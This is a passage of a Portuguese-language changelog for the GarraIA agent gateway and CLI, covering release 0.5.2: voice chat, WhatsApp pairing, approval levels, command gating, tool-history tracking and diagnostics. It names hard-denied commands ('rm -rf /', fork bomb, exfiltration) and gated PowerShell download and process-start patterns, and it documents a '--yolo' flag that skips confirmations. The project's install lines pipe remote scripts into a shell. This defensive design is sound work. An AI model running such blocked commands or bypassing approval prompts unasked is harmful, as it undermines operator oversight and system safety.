  `U+FE0F` seguem intactos. Letra acentuada precomposta (`U+00EF` no lugar de
  `i`) continua fora do alcance; exigiria decomposicao NFD.


## [0.5.2] - 2026-11-25

A v0.5.2 e a versao estavel da serie que passou por sete candidatos (rc1 a
rc7, de 2026-11-03 a 2026-11-22). Em relacao a v0.5.1:

- **Voice Chat continuo no Web Console** (#1754): a pagina `#/voice` inicia
  uma chamada uma vez, ouve sem apertar botao a cada turno, aceita interromper
  o GarraIA falando por cima e troca STT, modelo de conversa, TTS, voz e idioma
  no meio da chamada. Usa os servidores locais do `--with-voice` e as
  instancias OpenRouter ja configuradas; URL, chave e politica ficam no
  servidor, e STT/TTS nao tem fallback. A base de voz ganhou teto de tamanho,
  timeouts e clientes que nao seguem redirect.
- **Desktop configura quem responde, sem terminal** (#1700, #1816, #1824,
  #1826): passo "Quem responde" com o Ollama local ou o OpenRouter, testado
  com uma chamada real antes de dizer "pronto para conversar". O app detecta
  outro Garra na porta 3888 ou segurando a pasta de config, pede confirmacao
  antes de gravar na configuracao dele, guarda uma copia em `backups/` e
  recusa parear o WhatsApp por cima. `garraia start` recusa porta ocupada e
  diretorio de config em uso antes do boot (exit 69).
- **WhatsApp vinculado** (#1813, #1814, #1815, #1822): a conversa "Voce"
  conversa de verdade no modo "meu proprio numero", com opt-in explicito
  (`access.self_chat`, `garra whatsapp access self-chat on|off`) e teto de
  cadencia proprio; mensagem enviada durante o restart do gateway e
  respondida; nenhum descarte e mudo; reentrega com o mesmo id nao vira
  segunda resposta; um turno por chat de cada vez, em ordem; o backlog da
  reconexao vira um lote e uma resposta por chat.
- **Modos e nivel de aprovacao na CLI** (#1858): `garra chat --mode` e
  `/mode` aplicam os modos do gateway (`plan` como apelido do `architect`,
  somente leitura), e `agent.approval` declara o que fazer com o tier
  arriscado: `always` (padrao, sem mudanca), `session` (o mesmo pedido nao
  pergunta de novo na sessao) e `never-confirm`, com `--yolo` como atalho da
  sessao. O bloqueio definitivo (`rm -rf /`, fork bomb, exfiltracao) e o
  fail-closed sem canal de confirmacao nao mudam em nenhum nivel.
- **Gate de comandos** (#1791, #1861): leitura do ambiente pelo
  .NET/PowerShell, download por `WebClient`/BITS e
  `[Diagnostics.Process]::Start` pedem confirmacao; atribuicao na frente do
  comando, codigo pelo stdin e interpretador com versao no nome deixam de
  passar livres. No sentido contrario, um comando que apenas CITA um literal
  perigoso (`echo 'nunca rode rm -rf /'`) deixa de ser bloqueado, e a recusa
  diz ao modelo qual padrao casou.
- **`garra chat` lembra das ferramentas entre turnos** (#1708): o historico
  carrega chamadas e resultados pareados por id, inclusive a chamada
  interrompida por Ctrl+C. `cli_inspect`, `/status` e `/tools` leem a mesma
  fonte, reportam as permissoes efetivas do turno e os efeitos que o executor
  registrou (#1709, #1712).
- **Revisao remota e diagnostico com evidencia** (#1909, #1914, #1915):
  `repo_search`, `git_diff` e `code_review` nomeiam o escopo e o intervalo
  exato; `garra_diagnostics` diz o SHA-256 do executavel, o commit e a tag do
  build, o processo que responde e o instante da observacao; `garra_status`
  nao confunde RC com estavel; cada chamada de ferramenta termina com um
  desfecho classificado, a recusa nomeia a camada que barrou e chamada
  cancelada nao conta como falha.
- **Aprovacoes vinculadas ao workspace** (#1912): pendencias e concessoes
  lembradas passam a valer so para o workspace efetivo do turno, e testes
  novos provam que um "sim" e consumido uma vez so e nao sobrevive ao restart
  do gateway.
- **Fronteira de autorizacao dos turnos** (#1985): os caminhos do runtime
  que nao recebem contexto explicito passam a ser fail-closed (teto de
  leitura, sem prova de operador); o teto da superficie e o teto do principal
  viram camadas que se compoem, e nenhuma amplia a outra; a tarefa agendada
  roda com a autoridade de quem a criou. `garra tasks list|authorize|revoke`
  lista e reautoriza tarefas agendadas.
- **Encerramento limpo** (#1913): servidor MCP stdio encerra a arvore inteira
  de processos, o desligamento do gateway tem teto para canais e requisicoes
  penduradas, e o caminho com TLS encerra de forma graciosa.
- **Janelas de timeout e clientes HTTP** (#1790, #1792, #1793): `garra ask`
  cortado por `timeouts.llm` sai com exit 124; sondas usam `timeouts.health`
  e `garra mcp` usa `timeouts.mcp`; nenhum cliente HTTP do runtime segue
  redirect e credencial em query string e redigida.
- **Instaladores concluem o upgrade com o gateway rodando** (#1862, #1865),
  no `install.sh` e no `install.ps1`; `config.yml` gravado pela CLI preserva
  ordem, comentarios e chaves desconhecidas (#1825).
- **`garra skills mine|candidates|list`** (#1901, #1903): o pipeline de
  skills pela CLI, sem gateway.
- **Seguranca**: `Strict-Transport-Security` quando o transporte e https
  (#1895); teto declarado no corpo dos webhooks push (#1987); `rmcp` 3.9.0,
  wasmtime 50.0.3, SQLite 3.54, `jsonwebtoken` 12, `rustix`, `quinn`, `url`
  2.5.9 e `cookie` 0.18.3 fechando advisories RUSTSEC; re-auditoria de merito
  do ledger de supressoes do CodeQL (#1991).

Mudancas de comportamento visiveis: `DEBUG=1 node server.js` pede
confirmacao, como `node server.js`; `garra ask` em timeout sai com exit 124 em
vez de erro do provider; `garraia start` com a porta ou a pasta de config em
uso sai com exit 69; `plan` deixa de ser nome de modo desconhecido. O padrao
de `agent.approval` e `always` e o de `access.self_chat` sem a chave e o
comportamento anterior — o update nao muda nenhum dos dois.

Duas mudancas pedem atencao de quem atualiza (#1985): com o gateway **sem**
`gateway.api_key`, as tarefas de `/a2a/*` passam a rodar com teto de leitura
(sem `bash`, escrita ou envio de mensagem) — com a chave configurada nada
muda; e uma tarefa agendada criada antes desta versao numa sessao remota passa
a rodar so com leitura, avisando na primeira execucao, ate o operador
reautorizar com `garra tasks authorize <id> --yes` (sem `--yes` o comando so
mostra a tarefa e nao muda nada). Tarefa de sessao do operador nao muda.

Instalacao: `irm https://raw.githubusercontent.com/michelbr84/GarraRUST/main/install.ps1 | iex`
(Windows; o espelho que serve `text/plain`, #1873) ou
`curl -fsSL https://garraia.org/install.sh | sh` (Linux/macOS) — e o
`garra update` a partir do 0.5.1.

### Added
- O motor de QR do canal `whatsapp_linked` ganha rasterização para janela: `qr::png(payload, scale)` devolve um PNG em tons de cinza (8 bits, sem alfa, margem de 4 módulos conforme a norma) pronto para `<img>`/`drawImage` do app desktop, sem terminal.
- Sem dependência nova: o PNG é escrito à mão (chunks + CRC32 + zlib com blocos *stored*), então a crate `qrcode` segue com `default-features = false` e `image`/`svg` continuam fora do grafo.
- A polaridade é a da norma (módulo escuro = preto, fundo branco), diferente da do terminal — que desenha o claro porque o tema do terminal é desconhecido. A matriz é a mesma de `qr::modules`, um único motor.
- **Assistente do Desktop configura quem responde, sem terminal (#1700).** Uma
  instalacao limpa pareava o WhatsApp e nunca respondia: nada configurava o
  provedor de LLM, e o aviso mandava rodar `garraia init`, que nem existe no
  PATH do AppImage. O passo novo "Quem responde" oferece o Ollama local
  (detectado em `127.0.0.1:11434`, com os modelos instalados) ou o OpenRouter
  (chave + modelo), grava pelo `garraia config set-routing` com a chave no
  stdin (nunca em argv, nunca de volta na webview) e testa com uma chamada real
  (`garraia ask --json`), com motivo e dica quando falha. A tela Pronto so diz
  "pronto para conversar" com o teste ok; senao diz que o WhatsApp conectou mas
  o Garra nao conversa, e por que. O `/api/health` passa a avisar quando nao ha
  provedor registrado, e a instrucao do primeiro "oi" segue o modo (conversa
  "Voce" no proprio numero, #1813).
- **Teste do binario `garra chat` para a trilha de ferramentas com e sem `--persist` (#1708).** Contra um provedor OpenAI local roteirizado, o `garra chat` roda `file_write` de verdade e um segundo turno. Sem `--persist`, nenhum arquivo do diretorio da pessoa recebe a pergunta, os argumentos da ferramenta ou o id da chamada, e nao se cria `sessions.db` nem `history`. Com `--persist`, pergunta e trilha vao para o `sessions.db`. Nos dois casos o pedido do turno seguinte leva `tool_calls` e a mensagem `tool` pareados pelo id. Sem mudanca de producao.
- **E2E real cobre o par de ferramentas entre turnos em dois provedores (#1708).** Teste de integracao manda o `garra chat` contra dois provedores de verdade (Anthropic e um segundo, o OpenAI compativel) por HTTP local e afirma que o payload do turno seguinte carrega o `tool_use`/`tool_result` pareados pelo id no formato de cada protocolo, mais o caso de denegacao: operacao registrada no turno 1 aparece com o resultado real no payload do turno 2. Trava a correcao da #1708 contra regressao.
- **Testes do historico de ferramentas entre turnos no CLI (#1708).** Pelas mesmas funcoes que o REPL chama (runtime, `stream_turn`, `ToolTrail`, `anexar_turno`), um provedor que grava o pedido confirma que o turno seguinte recebe `ToolUse`/`ToolResult` pareados pelo id: escrita seguida de pergunta, escrita e leitura como dois ciclos distintos, e arquivo apagado por fora (a escrita anterior continua registrada e a ausencia chega como falha da leitura). Tambem confirma que `GARRAIA_TOOL_HISTORY=text|off` nao manda blocos estruturados. Sem mudanca de producao.
- **Conclusoes auditaveis: estrutura `Claim + EvidenceRef + VerificationStatus` (#1709).** Camada reutilizavel que descreve o que se sabe sobre uma acao e de onde veio o saber, alimentada pelo registro do executor (`TurnEvent`), nunca pela resposta do modelo. As cinco classes de evidencia (Observado, Inferido, Relatado, NaoVerificado, Falhou) fixam a semantica minima: ausencia de evidencia nao vira "nao aconteceu"; `Observado`/`Falhou` exigem `EvidenceRef` apontando para a execucao (id de chamada + resultado); `TextDelta`/`ToolStarted` sozinhos nao provam acao. Sem percentual arbitrario de confianca. Fatia de infraestrutura; a projecao de superficie (CLI/canais) e o E2E de divergencia vem em PRs seguintes.
- **`cli_inspect` passa a mostrar os efeitos de ferramenta que o executor
  registrou (#1709).** O agente conseguia o estado da sessão (versão, provider,
  gateway declarado, ferramentas liberadas), mas não a trilha do que de fato
  rodou — e uma pergunta como "você escreveu o arquivo?" só podia ser respondida
  de memória do modelo. A tool agora projeta a trilha que o `ToolTrail` fecha a
  cada turno em classes de evidência (`observado`, `falhou`, `nao_verificado`)
  com o id da chamada, usando a camada `garraia_agents::evidence` (#1709): só
  `Ok` do executor vira `observado` com referência; falha/bloqueio vira
  `falhou`; chamada interrompida ou em execução vira `nao_verificado` — ausência
  de resultado não é prova de que não aconteceu. A saída é limitada às últimas
  20 execuções com o total ao lado, não carrega `input`, `output`, `detail` nem
  caminho, e sem turno com ferramenta a seção responde `unverified` com motivo
  em vez de uma lista vazia que sugeriria "nada rodou".
- **Conclusoes auditaveis: projecao de superficie + deteccao de divergencia (#1709).** `SurfaceSummary` projeta `Claim` num sumario curto com proveniencia (classe de evidencia + id de execucao) para a camada de resposta; `detect_divergencia` compara a afirma do modelo contra o ledger do runtime e sinaliza `AfirmaSucessoMasLedgerFalhou` / `SemEvidenciaNoLedger` (ausencia de evidencia nunca vira "nao aconteceu"). O `/tool` da CLI passa a exibir o sumario com proveniencia; a saida completa continua sob demanda. Fatia 2; E2E de divergencia e testes de seguranca vem em PRs seguintes.
- **E2E multi-provedor do `cli_inspect` (#1712).** A tool real de inspecao passa a ser exercitada pelo fio em dois protocolos (Anthropic e OpenAI compativel): o provedor de teste pede `cli_inspect` em dois turnos e o payload do turno seguinte e afirmado campo a campo — gateway/MCP como **declarados** (`live_verification: unavailable_from_cli`), permissao vinda do snapshot do dispatch, a propria tool listada como liberada e nenhum campo sensivel (url/env/args) projetado. Fecha o criterio E2E da #1712 com gateway desligado: a unica porta que a CLI fala e a do provedor, e credencial rotulada da configuracao nao atravessa o payload; o guarda foi visto vermelho antes do verde. Junto vai um guarda de fiacao que impede o prompt de ser montado sem anunciar o `cli_inspect` (a tool e registrada depois dele) — a regressao que faria o agente voltar a dizer que nao sabe a propria versao.
- E2E do `cli_inspect` passa a provar, pelo fio e nos dois provedores, a semântica de identidade que a #1712 exige: `provider_selected` (seleção da CLI), `model_requested` (seleção corrente, acompanhando a troca de `/model`) e `last_turn` (o que o turno realmente usou) são campos distintos. No caminho de streaming — o do REPL — o relatório declara `model_confirmed_by_provider: false` e `source: runtime_requested_model`, em vez de apresentar o modelo pedido como confirmado; trocar o modelo entre turnos muda `model_requested` sem reescrever o modelo do turno anterior.
- `fix`: no streaming sem override, o último modelo do turno passa a cair para o modelo configurado do provider; antes o `/status` mostrava o nome em branco ("Ultimo modelo:  (pedido; o provider nao confirmou)") porque `effective_model` era vazio.
- **Voice Chat continuo no Web Console (#1754).** Nova pagina `#/voice`: inicia
  uma chamada uma vez, fala sem apertar botao a cada turno, interrompe o GarraIA
  falando por cima e troca STT, modelo de conversa, TTS, voz e idioma no meio da
  chamada sem perder a sessao. Captura por AudioWorklet (PCM 16 kHz) com VAD por
  energia (pre-roll, fim de fala configuravel, teto de 30 s), STT por fala
  (`POST /api/voice/transcribe`), turno no `/ws` existente e TTS por frase
  (`POST /api/voice/synthesize`). Catalogo em `GET /api/voice/models`: servidores
  locais do `--with-voice` e instancias OpenRouter ja configuradas, filtradas por
  `architecture.*_modalities` (sem heuristica por nome), com preco como o
  provedor informa ("unidade nao informada"), horario da consulta e motivo de
  indisponibilidade; speech-to-speech aparece como nao executavel. O navegador
  so escolhe IDs: URL, chave e politica de roteamento ficam no servidor, e STT/TTS
  nao tem fallback. ADR 0027, plan 0366 e `docs/voice.md`. Validacao com
  microfone e alto-falante reais segue pendente.
- **`/ws` ganha `turn_id`, `stop` por turno e contexto de voz fiel (#1754).**
  Opt-in e aditivo: com `turn_id`, todo frame do turno o leva de volta e um
  `stop` de turno velho nao derruba o turno atual; com `voice: true`, a resposta
  diz quem respondeu (`provider`, `model`, `fallback`), o `stop` aceita
  `heard_chars` e o historico separa o trecho falado do gerado e nao ouvido.
  Cliente sem esses campos recebe os frames de sempre.
- **Latencia de `GET /v1/me/export` medida em cenario reproduzivel (#1801).**
  Novo teste de integracao `rest_v1_me_export_perf`: 10 mil mensagens da
  titular em dois grupos, pelo router autenticado contra PostgreSQL real, com
  o corpo consumido inteiro e conteudo/isolamento validados fora da janela
  medida. O teste afirma so a referencia historica de 30 s e reporta p50/p95;
  receita (`run.sh`), maquina, versoes, SHA e amostras cruas ficam em
  `benches/data-export/`. O cenario registra tambem o teto do endpoint: com
  10 mil mensagens o export traz 5 000 e declara o corte em
  `truncated_sections`.
- **Cobertura HTTP de anonimização de titular (#1802).** O endpoint destrutivo
  `POST /v1/me/anonymize` agora tem um cenário de integração contra PostgreSQL
  real: `401` sem JWT, `204` sem corpo/PII, e-mail e `provider_sub` com o token
  determinístico completo, status `anonymized`, sessão revogada, convites
  pendente e histórico migrados, auditoria `account.anonymized`, `409` na
  segunda chamada e isolamento de um segundo titular. A suíte usa o router
  autenticado e o harness `test-helpers`, não mock de SQL.
- **Opt-in da conversa "Você" (`access.self_chat`, #1822).** A conversa "Você" (o dono falando com o Garra pelo próprio número) passa a ter opt-in explícito: `access.self_chat: false` a mantém como bloco de notas (nada vai ao modelo); `true` declara o opt-in. Sem a chave vale o comportamento de sempre — a conversa vira turno quando o portão admite o próprio número (compat: nada muda no update). Acompanham o tri-estado: `garra whatsapp access self-chat on|off`, a ação `self-chat` do endpoint admin de acesso, export/import da política e a visão do operador. O assistente de primeiro uso grava a escolha explícita (`on` no modo "meu próprio número", `off` no restante — instalações novas nascem com ela declarada) e o `reset` volta com a conversa desligada.
- **Nível de aprovação `agent.approval` e `--yolo` no CLI (#1858, segunda
  fatia).** O knob declara o que o runtime faz com o tier arriscado de
  comando: `always` (default — comportamento atual) e `never-confirm`,
  que dispensa o **pedido** de confirmação onde existe canal. O `garra chat`
  ganha `--yolo` / `--dangerously-skip-permissions` como atalho da sessão:
  opt-in explícito, vence o config, nunca persiste e nunca é default. O
  hard-deny (`rm -rf /`, fork bomb, exfiltração) e o fail-closed de canal
  ausente continuam intocados em todos os níveis. Auditoria: sob
  `never-confirm` todo comando executado sai com registro de auditoria —
  `WARN` no log (`bash`, `run_tests`, `device_execute`) e linha JSONL em
  `<data_dir>/audit/never-confirm.jsonl` para o `bash`, com comando redigido,
  origem e timestamp. `/status` mostra o nível ativo. Documentado em
  `docs/hardening-gateway.md` §2.
- **Nível `session` no knob de aprovação (`agent.approval: session`, #1858).** O primeiro pedido arriscado de cada comando continua pausando e pedindo "sim"; aprovado, o **mesmo** pedido (igualdade da impressão digital `(ferramenta, assunto)`) não pergunta de novo até o fim da sessão — só no `(canal, sessão, remetente)` que aprovou. A lembrança fica na memória do processo (HMAC, nunca o comando cru), esquece após 1 h sem turno e guarda até 64 pedidos por sessão. Hard-deny, modo, teto da superfície e fail-closed sem canal não mudam; o default segue `always`. Vale na CLI (`garra chat`) e nos canais do gateway com escopo de aprovação.
- **`garra chat --mode` e `/mode` (#1858, primeira fatia).** O REPL do CLI
  ganha os mesmos modos de execucao do gateway e do Web Console (`search`,
  `architect`, `code`, `ask`, `debug`...), aplicados pelo mesmo `ToolGate` do
  runtime via `ExecContext::agent_mode`: `search`/`architect` sao somente
  leitura. `/mode` mostra o atual, `/mode <nome>` troca, `/mode off` volta ao
  "sem politica"; `/status` mostra o modo. Sem a flag nada muda. Nome
  desconhecido e erro, nunca portao aberto em silencio (`auto` avisa que roda
  sem politica quando a heuristica nao decide, como no gateway). O prompt do modo entra
  depois do prompt do CLI, que carrega o diretorio de trabalho. So restringe
  ferramentas: o tier de confirmacao do bash e o hard-deny ficam intocados — o
  nivel de aprovacao (`yolo`) segue em aberto na issue.
- **`plan` como nome de modo (#1858).** `garra chat --mode plan`, `/mode plan` e o header `X-Agent-Mode: plan` resolvem para `architect`, o modo de planejamento somente leitura: toda ferramenta nativa que muta (`file_write`, `bash`, `run_tests`, `device_execute`…) é negada, e ler/pesquisar segue permitido. É apelido, não política nova — o rótulo continua `architect`. Antes, `plan` era nome desconhecido: erro no `garra chat` e portão aberto no gateway.
- **Pipeline de skills pela CLI (#1901):** `garra skills mine`, `candidates` e `list` permitem minerar logs JSON SessionRecord, inspecionar candidatos globais e listar skills globais e de projeto sem gateway.
- `mine` preserva candidatos existentes, usa limiar padrao 2 e aceita `--sessions-dir`, `--threshold` e `--json`. Diretorio ausente ou sem arquivos JSON retorna `EX_NOINPUT` (66); limiar zero retorna `EX_USAGE` (2). Saida humana/JSON aplica a redacao do minerador e nomes de candidatos sao normalizados para arquivos portaveis.
- Os caminhos de skills instaladas seguem o registro compartilhado. Candidatos da CLI ficam em `~/.garra/skills/_candidates`; o endpoint do gateway ainda consulta candidatos de projeto (`./.garra/skills/_candidates`). Nao ha paridade entre essas duas listagens de candidatos.
- A releitura de candidatos recupera a contagem de sessoes gravada no corpo, em vez de sempre informar 1; arquivos legados sem contagem mantem fallback 1. Isso tambem afeta a listagem de candidatos do gateway.
- **`code_review` passa a dizer o intervalo exato que revisou (#1909).** O
  `git_diff` ja abria com a linha `Intervalo:`; a revisao por LLM seguia
  ecoando so o `commit_range` como texto, e `main..feature` e nome movel. O
  cabecalho da revisao agora traz `Intervalo: <de> (<SHA completo>) .. <ate>
  (<SHA completo>)` para `A..B` e `A^!`, `base comum de A (...) e B (...) .. B
  (...)` para `A...B`, `A (...) .. arvore de trabalho` para uma revisao so, e
  indice contra arvore de trabalho (com o `HEAD`) sem `commit_range`. As pontas
  sao resolvidas antes e o diff roda sobre os SHAs. Mudam dois comportamentos:
  ponta que nao e commit do repositorio recusa a revisao dizendo qual faltou, e
  um `git diff` que termina com erro (duas pontas sem base comum) sai como
  falha — antes os dois casos voltavam como "No diff output (no changes
  found)". O `-` inicial passa a ser recusado em cada ponta, nao so no comeco
  do `commit_range`. O `commit_range` e o `file_path` ecoados no cabecalho saem em
  uma linha so, e o stderr do git entra no erro recuado, para que nada do
  modelo desenhe uma linha `Intervalo:` forjada. O teto declarado da tool sobe de um para tres timeouts de git
  mais o do LLM. So leitura (`git rev-parse --verify`, mesmo endurecimento
  do diff); nenhuma raiz, jail ou modo mudou.
- **`git_diff` passa a dizer o intervalo exato que o `diff` comparou (#1909).**
  O `status` ja nomeava a revisao do checkout, mas o `diff` devolvia as mudancas
  sem dizer entre o que e o que: `main..feature` e nome movel, e o mesmo pedido
  feito duas vezes pode falar de commits diferentes. A resposta agora abre com
  `Intervalo: <de> (<SHA completo>) .. <ate> (<SHA completo>)`; sem commits no
  pedido, diz que a comparacao e indice contra arvore de trabalho e em qual
  `HEAD`. As pontas sao resolvidas antes e o diff roda sobre os SHAs, entao a
  linha nomeia exatamente o que foi comparado. Muda um comportamento: com uma
  ponta que nao e commit do repositorio (nome errado, vazia, `a..b` dentro de
  uma ponta), o diff nao roda e a recusa diz qual ponta faltou — antes o texto
  de erro do git voltava cru, e uma ponta vazia devolvia diff contra o `HEAD`.
  So leitura (`git rev-parse --verify`, com o mesmo endurecimento do resto da
  tool); nenhuma raiz, jail ou modo mudou.
- `garra_status` nao confunde RC com release estavel (#1914): o bloco
  `upstream` ganha `releases_all_api` (lista com os RCs) e `means`, que diz
  no proprio relatorio que `/releases/latest` so devolve a estavel mais nova
  e que a `version` nao distingue RC de estavel (os RCs saem com a versao
  pura do Cargo, `0.5.2` do rc1 ao final) nem build local de oficial. O
  relatorio nao deriva canal da versao. No relatorio aberto, aponta o
  SHA-256 de `garra_diagnostics` (`versao.executavel`, operator-only) contra
  o `.sha256` da release candidata; no restrito, diz so que a verificacao e
  do operador e nao esta disponivel ali.
- **`garra_diagnostics` diz se o processo roda o build instalado (#1914).**
  A entrada nova `versao.executavel`, logo depois de `versao.instalada`,
  traz o SHA-256 do executavel CARREGADO (no Linux/Android, `/proc/self/exe`,
  que abre a imagem em uso mesmo depois de o arquivo ter sido trocado) e o do
  arquivo INSTALADO hoje no caminho do executavel (sem o sufixo ` (deleted)`
  do procfs). Dois hashes lidos e iguais dao `ok`; diferentes dao `degradado`
  com "reinicie o gateway" — o caso de um `garra update` sem restart, que a
  versao do crate sozinha nao distingue (rc5 e rc6 saem os dois como
  `0.5.2`). Leitura negada sai `nao_verificado` com motivo fechado
  (`acesso_negado`, `nao_encontrado`, `falha_de_leitura`,
  `caminho_desconhecido`), estado `erro` e `iguais: null`:
  falta de leitura nunca vira igualdade. Plataforma sem handle para a imagem
  carregada (macOS, Windows) sai `nao_suportado`, com so o hash do instalado.
  Nenhum caminho entra no relatorio, e a tool continua so do operador e
  fail-closed. Build/revisao embutida, servico/PID e canal de release ficam
  para as proximas fatias da #1914.
- **`garra_diagnostics` diz quando o relatorio foi observado (#1914).** O
  relatorio do operador ganha `observado_em` (UTC ISO 8601 com `Z`, truncado
  no segundo) ao lado de `verificacoes`: o instante em que a coleta comecou,
  e o mesmo de onde `processo.servico` deriva o `iniciado_em`. E o que deixa
  comparar dois relatorios antes/depois de um update sem depender do relogio
  de quem leu. A recusa continua o minimo absoluto, so com `verificacoes`.
- **`garra_diagnostics` diz qual processo responde e quem o supervisiona
  (#1914).** A entrada nova `processo.servico`, logo depois de
  `versao.executavel`, traz o PID, o inicio do gateway em UTC (`iniciado_em`,
  ISO 8601 com `Z`) e o supervisor lido do proprio cgroup: unit systemd com
  escopo `usuario` (`systemctl --user`) ou `sistema`, ou `nenhum` quando o
  processo saiu de um terminal / `start -d`. Um restart muda PID e inicio,
  que e o que se compara antes/depois de um update. cgroup ilegivel sai
  `nao_verificado` com motivo e estado `erro` — nunca "sem supervisor"; fora
  do Linux, `nao_suportado`. Nada de `systemctl`, nada de argumento, nenhum
  caminho de cgroup no relatorio. O parser de cgroup do `garra restart`
  mudou para `garraia_common::systemd` para os dois usarem o mesmo.
  Contagem de reinicios da unit (`NRestarts`) fica fora: so sai do systemd.
- **`garra_diagnostics` diz de qual commit e tag saiu o binario (#1914).**
  `versao.instalada` ganha o bloco `build`: num build do GitHub Actions,
  `origem: "ci"` com a `revisao` (40 hex do `GITHUB_SHA`) e a `tag` quando o
  build rodou num push de tag (o caso da release, ex. `v0.5.2-rc5`); fora do
  Actions, `origem: "local"` e `estado: "nao_disponivel"`, sem revisao
  inventada. E o que separa o rc5 de um build posterior com a mesma versao
  `0.5.2`. Capturado em tempo de compilacao (nada de `git` no build.rs, nada
  de workflow alterado); revisao malformada e descartada junto com a tag, e
  o nome da tag passa por uma lista fechada de caracteres.
- **Chamada de ferramenta interrompida pelo cancelamento do turno agora fecha
  com o desfecho `cancelled` (#1915).** Cancelar um turno (Ctrl+C da
  `garra chat`, teto de parede, cliente que desistiu) descarta o futuro do turno;
  com uma ferramenta em andamento, o `ToolStarted` saia e o `ToolFinished` nunca
  vinha, e quem lia o fluxo ficava com a chamada aberta. Um vigia armado logo
  depois do inicio emite o fim com `outcome: cancelled` (`success: false`) se o
  futuro cair antes do fim normal; num `tool_program`, o passo fecha antes do
  envelope. E melhor esforco (`try_send` no `Drop`): a `garra chat` drena o canal
  depois do cancelamento e recebe o evento. O codigo novo chega aditivo ao frame
  `tool_finished` do `/ws` e ao resumo de tool do host MCP.
- **Cada chamada de ferramenta termina com um desfecho classificado, e nao com um
  `success: bool` (#1915).** O evento `ToolFinished` do runtime ganhou o campo
  `outcome` (`DesfechoDaChamada`): timeout, recusa de politica, ferramenta
  indisponivel, recusa do breaker, bloqueio do detector de loop, orcamento
  esgotado, pedido de confirmacao humana, erro e sucesso eram todos o mesmo
  `false`, e quem lia o evento nao tinha como saber o que houve. Os codigos sao
  os mesmos do registro local de confiabilidade (`success`, `timeout`,
  `denied_by_policy`, …), com dois novos para as recusas que sao do runtime e nao
  da ferramenta: `loop_blocked` e `budget_exhausted`. O frame `tool_finished` do
  `/ws` e o resumo de tool do host MCP levam o codigo num campo aditivo ao lado
  do `success`, que continua igual. O `success` do evento passa a ser derivado do
  desfecho na origem, para que os dois nao possam divergir.
- **O id da chamada de ferramenta chega ao `/ws` e ao host MCP (#1915).** Os
  frames `tool_started` e `tool_finished` ganharam o campo `call_id`, e cada item
  de `tool_calls` no envelope `garra.agent.v1` tambem. E o mesmo valor no inicio
  e no fim da chamada. Antes so o nome da ferramenta ia no frame, entao duas
  execucoes da mesma ferramenta no mesmo turno nao tinham como ser pareadas por
  quem lia o stream. Campo aditivo: quem nao o le nao muda. O valor e o que o
  provedor do modelo emitiu, limitado a 128 caracteres. Um id mais longo, ou
  com cara de credencial, sai com uma impressao do id inteiro no lugar do que
  foi tirado, entao ids distintos continuam distintos.
- **A recusa de uma ferramenta nomeia a camada que barrou (#1915).** No
  registro de capacidades (`garra_status`, `GET /admin/api/capabilities`) toda
  ferramenta negada saia com o mesmo `reason_code: policy` e a frase "modo da
  sessao ou teto de quem fala" — o agente nao sabia qual dos dois valia nem o
  que mudaria o estado, e `bash`, `file_write` e uma ferramenta MCP conectada
  apareciam com o mesmo motivo. Uma linha `denied` agora traz `denied_by`
  (`mode` | `principal_ceiling` | `mode_and_principal_ceiling`) e
  `denied_because` (`no_tools` | `denied_by_name` | `denied_capability` |
  `unclassified` | `not_in_allowlist`), com motivo e remediacao proprios:
  modo e do usuario (`/mode`), teto e do operador e trocar de modo nao
  resolve, e MCP sem anotacao e "classificacao ausente", nao defeito de
  conexao. O texto nao cita nome de modo, politica nem servidor, e nao sugere
  contorno; no turno restrito (quem le pode nao ser o operador) a
  ferramenta sem classe e so "assunto do operador", e o caminho de declara-la
  pelo nome aparece apenas nas superficies do operador. `reason_code` continua `policy` e os campos novos sao aditivos;
  sem portao conhecido a linha fica generica, como antes. A explicacao e o
  enforcement leem a mesma funcao (`recusa_da_politica`), e um teste varre
  modo x teto x ferramenta para provar que nao divergem. O painel admin
  (`?session_id=`) passa a compor o teto de superficie nas sessoes remotas
  fora do WhatsApp, como o turno faz: antes ele mostrava como liberada (ou
  negada so pelo modo) uma ferramenta que o turno real barrava pelo teto. Nenhum modo, teto,
  raiz ou jail foi alterado.
- **ADR 0028 (proposto) mapeia a saida do `chrono`/`chrono-tz` unmaintained (#1938).**
  O `chrono` continua no `Cargo.lock` mesmo com o nosso codigo migrado: o
  `teloxide-core 0.13`, o `rmcp 3.9` (e 3.11) e o `rrule 0.14`
  o exigem sem feature para desligar, e o `rrule` tambem exige o `chrono-tz`.
  A excecao que vence em 2026-12-31 nao pode ser retirada por esforco local; o
  ADR propoe renova-la com essa evidencia (decisao do dono), reduzir ja as
  arestas que so nos escolhemos (`lopdf`, `poise`, `croner`) e, quando o upstream
  liberar, migrar para `jiff` com um newtype unico na fronteira do `sqlx`, que
  nao suporta `jiff`. Nenhum codigo, `deny.toml` ou `.cargo/audit.toml` muda.
- **`garra tasks`: listar e reautorizar tarefas agendadas (#1985).** `tasks
  list` mostra as tarefas em aberto e se cada uma tem autoridade gravada;
  `tasks authorize <id>` mostra o texto que o agente vai receber e, com
  `--yes`, da a tarefa acesso de operador nas proximas execucoes; `tasks
  revoke <id>` desfaz. Le e grava o `sessions.db` direto, como o `garra runs`.
  E a resposta da tarefa agendada passa a comecar por um aviso quando um teto
  barra o que ela pediu, ou quando ela roda com acesso reduzido. O aviso fica
  no historico da sessao e no ledger de runs; a entrega ativa ao canal
  continua existindo so no Telegram.

### Changed
- **Justificativa das excecoes de `zbus_names`/`zvariant` reavaliada (#1667).**
  O comentario do `deny.toml` e o espelho em `.cargo/audit.toml` afirmavam que o
  bloqueio era o `notify-rust` 4.18.2 "a mais nova, ainda em zbus 5". Isso
  deixou de ser verdade em 2026-11-08, quando o `notify-rust` 4.19.0 passou a
  declarar `zbus ^6`; o que mantem o `zbus` 5 no grafo e o proprio
  `tauri-plugin-notification`, que declara `zbus ^5` direto em todas as versoes
  publicadas (2.8.0, 2.8.1 e 3.0.0-alpha.3) — comprovado com
  `cargo tree -i zbus_names`. Nenhuma decisao de gate muda: os tres `RUSTSEC`
  seguem `unmaintained`, sem advisory de vulnerabilidade, com o prazo
  `EXPIRA 2026-12-31` intacto e verificado por
  `scripts/security/check_deny_exceptions_expiry.py`. O registro importa porque
  bumpar o `notify-rust` sozinho adicionaria um segundo `zbus` ao grafo sem
  remover as crates e pareceria (falsamente) que a excecao podia sair.
